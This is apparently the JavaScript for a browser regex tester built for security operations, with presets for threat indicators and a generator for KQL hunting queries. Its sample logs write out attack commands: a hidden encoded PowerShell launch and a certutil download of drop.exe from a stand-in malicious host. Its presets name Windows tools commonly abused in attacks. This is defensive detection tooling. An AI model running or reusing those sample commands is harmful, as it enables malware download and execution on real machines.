(() => {
  const $ = (id) => document.getElementById(id);
  if (!$("tool-regex")) return;

  const esc = (s) =>
    String(s || "").replace(/[&<>"']/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[c]));

  const PRESETS = {
    ipv4: String.raw`\b(?:(?:25[0-5]|2[0-4]\d|1?\d?\d)\.){3}(?:25[0-5]|2[0-4]\d|1?\d?\d)\b`,
    cve: String.raw`CVE-\d{4}-\d{4,7}`,
    url: String.raw`https?:\/\/[^\s"'<>)\]]+`,
    sha256: String.raw`\b[a-f0-9]{64}\b`,
    psenc: String.raw`(?:powershell|pwsh)(?:\.exe)?.*?\s-(?:e|en|enc|encodedcommand)\s+([A-Za-z0-9+/=]{16,})`,
    lolbins: String.raw`\b(?:certutil|mshta|rundll32|regsvr32|bitsadmin|wscript|cscript|msiexec|wmic|cmstp)\.exe\b`,
    winpath: String.raw`[A-Za-z]:\\(?:[^\\/:*?"<>|\r\n]+\\)*[^\\/:*?"<>|\r\n]+`,
    email: String.raw`[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,63}`
  };

  const SAMPLE_LOGS = `2026-12-17T17:10:02Z WIN-SRV01 DeviceProcessEvents powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=
2026-12-17T17:11:18Z WIN-WS04 DeviceProcessEvents C:\\Windows\\System32\\certutil.exe -urlcache -f https://cdn-update.evil.example/drop.exe C:\\Users\\Public\\drop.exe
2026-12-17T17:12:44Z LINUX-EDGE01 AlertInfo Exploited CVE-2024-1709 from 185.220.101.45 -> sha256 e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855
2026-12-17T17:14:01Z M365 EmailEvents Sender=billing@support-verify.top Clicked=https://login-check.example/auth`;

  const flags = new Set(["g", "i", "m"]);
  let lastMatches = [];
  let lastKql = "";

  const buildKqlSnippet = (pattern) => {
    const [table, field] = ($("rx-kql-field").value || "DeviceProcessEvents|ProcessCommandLine").split("|");
    // KQL RE2 uses (?i) inline for case-insensitive; verbatim @"..." escapes only " as ""
    const prefix = flags.has("i") ? "(?i)" : "";
    const kqlEscaped = `${prefix}${pattern}`.replace(/"/g, '""');
    return [
      `${table}`,
      `| where Timestamp > ago(7d)`,
      `| where ${field} matches regex @"${kqlEscaped}"`,
      `| project Timestamp, DeviceName, ${field}`,
      `| order by Timestamp desc`
    ].join("\n");
  };

  const run = () => {
    const pattern = $("rx-pattern").value;
    const text = $("rx-input").value;
    const errEl = $("rx-error");
    lastMatches = [];

    const { el, replace, highlightMatchesNodes } = window.SecDOM;
    if (!pattern) {
      errEl.classList.add("is-hidden");
      $("rx-count").textContent = "0 matches";
      $("rx-highlight").textContent = text;
      replace($("rx-groups-body"), el("tr", null, el("td", { colspan: "4", class: "metric-dim" }, "Enter a regex pattern or pick a SOC preset above.")));
      lastKql = buildKqlSnippet(".*");
      $("rx-kql-out").textContent = lastKql;
      return;
    }

    let re;
    try {
      const flagStr = Array.from(flags).join("");
      re = new RegExp(pattern, flagStr.includes("g") ? flagStr : flagStr + "g");
      errEl.classList.add("is-hidden");
    } catch (err) {
      errEl.classList.remove("is-hidden");
      replace(errEl, el("strong", null, "Invalid Regex: "), el("span", null, err.message));
      $("rx-count").textContent = "Error";
      $("rx-highlight").textContent = text;
      return;
    }

    const matches = [];
    let m;
    let guard = 0;
    while ((m = re.exec(text)) !== null && guard < 500) {
      guard++;
      matches.push({ value: m[0], groups: m.slice(1), index: m.index, end: m.index + m[0].length });
      if (m[0].length === 0) re.lastIndex++;
      if (!flags.has("g")) break;
    }

    lastMatches = matches.map((x) => x.value);
    $("rx-count").textContent = `${matches.length} match${matches.length === 1 ? "" : "es"}`;

    if (text) {
      replace($("rx-highlight"), highlightMatchesNodes(text, matches.map((x) => ({ start: x.index, end: x.end }))));
    } else {
      replace($("rx-highlight"), el("span", { class: "metric-dim" }, "(empty)"));
    }

    replace($("rx-groups-body"), ...(matches.length
      ? matches.slice(0, 60).map((hit, i) => el("tr", null,
          el("td", { class: "mono" }, String(i + 1)),
          el("td", { class: "mono" }, hit.value),
          el("td", { class: "mono", style: "font-size:0.75rem;" },
            hit.groups.length
              ? hit.groups.map((g, gi) => el("span", { class: "badge badge-muted", style: "margin-right:0.25rem;" }, `$${gi + 1}: ${g ?? ""}`))
              : el("span", { class: "metric-dim" }, "—")
          ),
          el("td", { class: "mono" }, String(hit.index))
        ))
      : [el("tr", null, el("td", { colspan: "4", class: "metric-dim" }, "No matches found."))]));

    lastKql = buildKqlSnippet(pattern);
    $("rx-kql-out").textContent = lastKql;
  };

  document.querySelectorAll("[data-flag]").forEach((btn) => {
    btn.addEventListener("click", () => {
      const f = btn.dataset.flag;
      if (flags.has(f)) {
        flags.delete(f);
        btn.classList.remove("active");
      } else {
        flags.add(f);
        btn.classList.add("active");
      }
      run();
    });
  });

  document.querySelectorAll("[data-preset]").forEach((btn) => {
    btn.addEventListener("click", () => {
      const p = PRESETS[btn.dataset.preset];
      if (!p) return;
      $("rx-pattern").value = p;
      if (!$("rx-input").value.trim()) $("rx-input").value = SAMPLE_LOGS;
      run();
    });
  });

  $("rx-pattern").addEventListener("input", run);
  $("rx-input").addEventListener("input", run);
  $("rx-kql-field").addEventListener("change", run);
  $("rx-sample").addEventListener("click", () => {
    $("rx-input").value = SAMPLE_LOGS;
    run();
  });

  const copyBtn = (id, getText) => {
    const btn = $(id);
    if (!btn) return;
    btn.addEventListener("click", async () => {
      try {
        await navigator.clipboard.writeText(getText());
        const orig = btn.textContent;
        btn.textContent = "✓ Copied!";
        setTimeout(() => { btn.textContent = orig; }, 1500);
      } catch (_) {}
    });
  };

  copyBtn("rx-copy-kql", () => lastKql);
  copyBtn("rx-copy-matches", () => Array.from(new Set(lastMatches)).join("\n"));
  copyBtn("rx-copy-dynamic", () => {
    const uniq = Array.from(new Set(lastMatches));
    return `dynamic([${uniq.map((s) => `"${s.replace(/\\/g, "\\\\").replace(/"/g, '\\"')}"`).join(", ")}])`;
  });

  // Pre-load sample so the tool looks alive immediately
  $("rx-pattern").value = PRESETS.lolbins;
  $("rx-input").value = SAMPLE_LOGS;
  run();
})();
